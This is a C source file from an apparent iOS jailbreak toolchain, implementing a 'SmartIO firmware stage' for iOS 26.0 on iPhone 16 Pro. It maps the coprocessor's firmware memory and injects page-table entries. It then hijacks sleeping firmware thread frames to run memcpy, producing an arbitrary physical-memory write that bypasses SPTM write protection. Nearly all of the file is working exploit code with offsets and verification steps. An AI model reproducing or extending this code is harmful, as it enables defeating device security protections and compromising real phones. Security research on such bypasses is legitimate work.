/*
 * smartio_fw_stage.c — SmartIO firmware stage (SPTM bypass core)
 * iOS 26.0 (23A341) / t8140 / iPhone 16 Pro
 *
 * Adapted from iOS 18.6.2 — code primitive VAs updated per shift groups A-D.
 * RTKit version string absent in 26.0; carveout verification uses structural
 * fallback (patchbay TLV + page table L1 + watermark scan).
 * Watermark fixed: 0x7777777777777700 (was 0x7777777777007777 — encoding bug).
 *
 * Dependencies: libjailbreak primitives/translation/info (kread/kwrite/kmap/phystokv).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <stdbool.h>

#include "primitives.h"
#include "translation.h"
#include "info.h"
#include "pte.h"
#include "smartio_fw_offsets.h"

/* ---------------- 状态 ---------------- */
static void    *g_fw_map = NULL;   /* carveout 的用户态映射（Dopamine kmap(pa)） */
static uint64_t g_fw_base = 0;     /* carveout 物理基址 */
static uint64_t g_fw_size = 0;
static uint64_t g_fw_slide = 0;    /* SRSA：link VA → runtime VA 的加数 */
static int      g_fw_ready = 0;

static inline uint64_t fw_rt(uint64_t link_va) { return link_va + g_fw_slide; }
static inline uint8_t *fw_ptr(uint64_t img_off) { return (uint8_t *)g_fw_map + img_off; }

/* ---------------- 初始化 ---------------- */
int smartio_fw_stage_init(uint64_t carveout_pa, uint64_t carveout_size)
{
	if (g_fw_ready) return 0;
	if (!carveout_pa || carveout_size < FW_IMAGE_SIZE_MAX) return -1;

	void *map = NULL;
	if (kmap(carveout_pa, carveout_size, &map) != 0 || !map) return -2;

	g_fw_map  = map;
	g_fw_base = carveout_pa;
	g_fw_size = carveout_size;

	/* Carveout verification — structural fallback for iOS 26.0 (RTKit string absent).
	 * Three independent checks: patchbay TLV structure, page table L1, watermark. */
#if FW_IDENTIFY_USE_FALLBACK
	{
		int checks = 0;
		/* Check 1: patchbay area starts with printable ASCII tag and has
		 * non-zero data after it (iBoot fills these at boot).
		 * TLV format: 4-byte tag + 4-byte size + value (NOT u64 size —
		 * confirmed by +9 byte shift from RTLL entry: 4+4+1=9). */
		uint8_t *pb = fw_ptr(FW_PATCHBAY_VM);
		if (pb[0] >= 'A' && pb[0] <= 'Z' && pb[1] >= 'A' && pb[1] <= 'z') {
			uint32_t tsz = 0;
			memcpy(&tsz, pb + 4, 4);
			if (tsz > 0 && tsz <= 256) checks++;
		}

		/* Check 2: page table pool L1[0] is a valid table descriptor.
		 * Firmware MMU is initialized by iBoot; L1[0] must point to L2. */
		uint64_t l1e = *(uint64_t *)fw_ptr(FW_PAGE_TABLES_VM);
		if ((l1e & 3) == 3 && (l1e & PTE_L3_OUT_MASK) != 0) checks++;

		/* Check 3: at least one FRAME_WATERMARK exists in the image
		 * (sleeping thread frames are initialized by RTKit scheduler). */
		for (uint64_t off = 0xE8; off + FRAME_SIZE <= FW_IMAGE_SIZE_MAX; off += 8) {
			if (*(uint64_t *)fw_ptr(off) == FRAME_WATERMARK) { checks++; break; }
		}

		printf("[fw] structural verification: %d/3 checks passed\n", checks);
		if (checks < 2) {
			printf("[fw] carveout verification failed (need >=2/3)\n");
			g_fw_map = NULL;
			return -3;
		}
	}
#else
	if (memcmp(fw_ptr(FW_VERSION_STRING_VM), FW_VERSION_STRING_VAL,
	           sizeof(FW_VERSION_STRING_VAL)) != 0) {
		printf("[fw] version string mismatch @+0x%llx: %.16s\n",
		       (unsigned long long)FW_VERSION_STRING_VM,
		       (char *)fw_ptr(FW_VERSION_STRING_VM));
		g_fw_map = NULL;
		return -3;
	}
#endif

	/* SRSA slide（patchbay TLV @0x4301c；Phase-1 #2 验证布局假设） */
	uint8_t *p = fw_ptr(FW_PATCHBAY_SLIDE_VM);
	uint64_t v = 0;
	memcpy(&v, p, 8);
	/* 保守处理：非零即认为是 slide 候选；布局若不符，Phase-1 dump 后修正偏移 */
	if (v) g_fw_slide = v;
	printf("[fw] carveout=0x%llx size=0x%llx slide=0x%llx\n",
	       (unsigned long long)g_fw_base, (unsigned long long)g_fw_size,
	       (unsigned long long)g_fw_slide);
	g_fw_ready = 1;
	return 0;
}

/* ---------------- Phase-1 六项只读探测 ---------------- */
int smartio_fw_stage_probe(void)
{
	if (!g_fw_ready) return -1;

	/* #2 patchbay TLV area dump (structure validation).
	 * Format: 4-byte tag + 4-byte size (uint32) + value.
	 * (Confirmed by +9 byte RTLL shift: 4+4+1=9, not 4+8+value.) */
	printf("[P1-2] patchbay TLV @+0x%llx:\n", (unsigned long long)FW_PATCHBAY_VM);
	for (uint8_t *p = fw_ptr(FW_PATCHBAY_VM), *end = fw_ptr(FW_PATCHBAY_VM + 0x200);
	     p + 8 <= end; ) {
		char tag[5] = {0};
		uint32_t sz = 0;
		memcpy(tag, p, 4);
		memcpy(&sz, p + 4, 4);
		if (!tag[0]) break;
		uint64_t val = 0;
		if (sz == 8 && p + 8 + 8 <= end) memcpy(&val, p + 8, 8);
		else if (sz == 4 && p + 8 + 4 <= end) { uint32_t v32 = 0; memcpy(&v32, p + 8, 4); val = v32; }
		printf("       %.4s size=%u val=0x%016llx\n", tag,
		       (unsigned int)sz, (unsigned long long)val);
		p += 8 + sz;
	}

	/* #3 页表池非零分布（布局假设验证） */
	{
		size_t nz = 0;
		for (uint64_t off = 0; off < FW_PAGE_TABLES_SIZE; off += 8)
			if (*(uint64_t *)(fw_ptr(FW_PAGE_TABLES_VM) + off)) nz++;
		printf("[P1-3] 页表池 0x%llx..: 非零槽 %zu / %llu\n",
		       (unsigned long long)FW_PAGE_TABLES_VM, nz,
		       (unsigned long long)(FW_PAGE_TABLES_SIZE / 8));
	}

	/* #4 mmu_config 头 8 字节 */
	printf("[P1-4] __mmu_config @0x%llx: 0x%016llx\n",
	       (unsigned long long)FW_MMU_CONFIG_VM,
	       (unsigned long long)*(uint64_t *)fw_ptr(FW_MMU_CONFIG_VM));

	/* #5 线程帧水印扫描 + 帧字段 dump */
	{
		int nhit = 0;
		for (uint64_t off = 0xE8; off + FRAME_SIZE <= g_fw_size && nhit < 64; off += 8) {
			if (*(uint64_t *)fw_ptr(off) != FRAME_WATERMARK) continue;
			uint64_t f = off - 0xE8;
			nhit++;
			printf("[P1-5] frame@0x%llx ELR=0x%016llx SPSR=0x%llx CPACR=0x%llx x30=0x%016llx x0=0x%016llx\n",
			       (unsigned long long)f,
			       (unsigned long long)*(uint64_t *)fw_ptr(f + FRAME_ELR),
			       (unsigned long long)*(uint64_t *)fw_ptr(f + FRAME_SPSR),
			       (unsigned long long)*(uint64_t *)fw_ptr(f + FRAME_CPACR),
			       (unsigned long long)*(uint64_t *)fw_ptr(f + FRAME_X30),
			       (unsigned long long)*(uint64_t *)fw_ptr(f));
		}
		if (!nhit) printf("[P1-5] 无水印帧命中 —— thread+0x48 帧假设需复核\n");
	}

	/* #6 写权限探测：1 字节写读还原（全链最关键前提） */
	{
		uint8_t *probe = fw_ptr(FW_PROBE_OFFSET);
		uint8_t orig = *probe;
		*probe = orig ^ 0xFF;
		uint8_t rb = *probe;
		*probe = orig;
		printf("[P1-6] 固件区写探测: %s (orig=0x%02x rb=0x%02x)\n",
		       rb == (uint8_t)(orig ^ 0xFF) ? "可写 ✓" : "被拦截 ✗ 全链不成立",
		       orig, rb);
		return rb == (uint8_t)(orig ^ 0xFF) ? 0 : -2;
	}
}

/* ---------------- 证明模块（smartio_proof.c）用的只读访问器 ---------------- */
/* 返回 carveout kmap 映射内 img_off 处的直接指针（IOSurface kmap 路径，
 * 与 physmap 读取路径互相独立 —— Stage B 用它做第二读路径）。 */
void *smartio_fw_kmap_ptr(uint64_t img_off)
{
	if (!g_fw_ready || img_off >= g_fw_size) return NULL;
	return fw_ptr(img_off);
}

uint64_t smartio_fw_base(void)
{
	return g_fw_ready ? g_fw_base : 0;
}

/* ---------------- 固件页表：加一条 L3 映射 ----------------
 * 走固件自己的页表（标准 ARMv8，T0SZ=30 → L1 仅 entry0）：
 *   L1(pool+0)[0] → L2 表 → 找一条零 L2 槽？不 —— L2 槽都有效，
 *   进入各 L3 表找零 entry。新 entry 所在 (l2idx,l3idx) 即新 VA。
 * 返回该 PA 对应的固件 runtime VA，并把 pool 槽偏移记录到 *pool_entry_img_off。 */
static int fw_add_mapping(uint64_t page_pa, uint64_t *va_out, uint64_t *pool_entry_img_off)
{
	uint64_t *pool = (uint64_t *)fw_ptr(FW_PAGE_TABLES_VM);

	/* L1 entry0 → L2 表（同为池内物理页） */
	uint64_t l1e = pool[0];
	if ((l1e & 3) != 3) { printf("[fw] L1[0] 无效: 0x%llx\n", (unsigned long long)l1e); return -1; }
	uint64_t l2_img_off = (l1e & PTE_L3_OUT_MASK) - g_fw_base;
	if (l2_img_off + 0x4000 > g_fw_size) { printf("[fw] L2 表不在 carveout 内\n"); return -1; }
	uint64_t *l2 = (uint64_t *)fw_ptr(l2_img_off);

	/* 遍历 L2 → 各 L3 表 → 找零 entry（优先高 l3idx，远离固件常用低 VA） */
	for (int l2idx = 2047; l2idx >= 0; l2idx--) {
		uint64_t l2e = l2[l2idx];
		if ((l2e & 3) != 3) continue;
		uint64_t l3_img_off = (l2e & PTE_L3_OUT_MASK) - g_fw_base;
		if (l3_img_off + 0x4000 > g_fw_size) continue;
		uint64_t *l3 = (uint64_t *)fw_ptr(l3_img_off);
		for (int l3idx = 2047; l3idx >= 0; l3idx--) {
			if (l3[l3idx]) continue;
			/* 找到空槽：写 PTE（固件原型 0x403 = Valid|table|AF，第 29 步） */
			l3[l3idx] = page_pa | PTE_PROTO;
			if (va_out) *va_out = ((uint64_t)l2idx << 25) | ((uint64_t)l3idx << 14);
			if (pool_entry_img_off) *pool_entry_img_off = l3_img_off + (uint64_t)l3idx * 8;
			return 0;
		}
	}
	printf("[fw] 页表池无空 L3 entry\n");
	return -2;
}

/* ---------------- 线程帧 ---------------- */
/* Arm a sleeping thread's frame: scan for watermark, set ELR/GPRs, wait for wake.
 * x30 = dead_loop (0x2040 in 26.0): thread stays in wfi after memcpy returns.
 * Context-switch frame layout: x30@0xF0, SP@0xF8 (SP slot must NOT be overwritten). */
static int fw_arm_frame(uint64_t x0, uint64_t x1, uint64_t x2, uint64_t elr)
{
	for (uint64_t off = 0xE8; off + FRAME_SIZE <= g_fw_size; off += 8) {
		if (*(uint64_t *)fw_ptr(off) != FRAME_WATERMARK) continue;
		uint8_t *f = fw_ptr(off - 0xE8);
		/* SPSR sanity：只动曾运行过的睡眠帧（EL1t/EL1h，DAIF 已屏蔽） */
		uint64_t spsr = *(uint64_t *)(f + FRAME_SPSR);
		if (spsr != 0x3C4 && spsr != 0x3C5) continue;

		*(uint64_t *)(f + 0x00)            = x0;
		*(uint64_t *)(f + 0x08)            = x1;
		*(uint64_t *)(f + 0x10)            = x2;
		*(uint64_t *)(f + FRAME_X30)       = fw_rt(FW_DEAD_LOOP_VM);
		*(uint64_t *)(f + FRAME_ELR)       = fw_rt(elr);
		*(uint64_t *)(f + FRAME_SPSR)      = 0x3C4;
		*(uint64_t *)(f + FRAME_CPACR)     = 0x300000;
		*(uint64_t *)(f + FRAME_FPSR_FPCR) = 0x10;
		return 0;
	}
	return -1;
}

static int fw_arm_memcpy_frame(uint64_t dst_fw_va, uint64_t src_fw_va, uint64_t len)
{
	return fw_arm_frame(dst_fw_va, src_fw_va, len, FW_MEMCPY_VM);
}

/* 清缓存帧：dcache_op_poc(0) → 全级 dc csw（按 set/way 清到 PoC）。
 * 必要性：我们的映射是 Normal Write-Back（MAIR attr0=0xFF），写可能只落在
 * SmartIO 自己的缓存里，AP 侧（kernel 读回 / MMU 走表）看不到 → 必须显式清。
 * op 码实测：x0<2 = 清(csw)；=2 失效(isw)；>2 清+失效(cisw)。 */
static int fw_arm_dcache_clean_frame(void)
{
	return fw_arm_frame(0, 0, 0, FW_DCACHE_OP_POC_VM);
}

/* ---------------- 对外写原语：向任意物理地址写 8 字节 ----------------
 * 目标页被映进固件 VA → 暂存值写入镜像 scratch → 布置 memcpy 帧 →
 * 等待线程唤醒执行 → kernel 侧读回校验 → 撤掉 pool PTE。
 * 注意：执行成功的帧会被 dead_loop 烧掉（v1 行为；每帧一次写）。 */
int smartio_fw_write64(uint64_t pa, uint64_t val)
{
	if (!g_fw_ready) return -1;
	if (pa & 7) return -2;

	uint64_t page_pa = pa & ~FW_PAGE_MASK;
	uint64_t dst_fw_va = 0, pool_slot = 0;
	if (fw_add_mapping(page_pa, &dst_fw_va, &pool_slot) != 0) return -3;
	uint64_t dst = dst_fw_va + (pa & (FW_PAGE_MASK));

	/* 暂存值 → 镜像 scratch；src = scratch 的 runtime VA */
	*(uint64_t *)fw_ptr(FW_SCRATCH_OFFSET) = val;
	uint64_t src = fw_rt(FW_SCRATCH_OFFSET);

	int r = fw_arm_memcpy_frame(dst, src, 8);
	if (r != 0) {
		*(uint64_t *)fw_ptr(pool_slot) = 0;   /* 撤 PTE */
		return -4;
	}

	/* 等待唤醒执行：kernel 侧读目标（physmap 通道，读不受 SPTM 写保护限制） */
	r = -5;
	for (int i = 0; i < 100; i++) {
		usleep(100 * 1000);
		if (kread64(phystokv(pa)) == val) { r = 0; break; }
	}

	/* 读回不一致：很可能是写只落在 SmartIO 缓存里（Normal WB + 非共享域）。
	 * 补一帧"清缓存"（dc csw 清到 PoC）再验一次——多烧一个帧，换来可诊断性。 */
	if (r != 0) {
		if (fw_arm_dcache_clean_frame() == 0) {
			for (int i = 0; i < 30; i++) {
				usleep(100 * 1000);
				if (kread64(phystokv(pa)) == val) { r = 0; break; }
			}
			if (r == 0) printf("[fw] 写 0x%llx 经清缓存后可见 → 确认存在缓存一致性缺口\n",
			                   (unsigned long long)pa);
		}
	}

	*(uint64_t *)fw_ptr(pool_slot) = 0;       /* 无论成败撤 PTE */
	if (r != 0) printf("[fw] 写 0x%llx 未在 10s(+3s) 内生效（线程未唤醒/被拦/偏移错）\n",
	                   (unsigned long long)pa);
	return r;
}
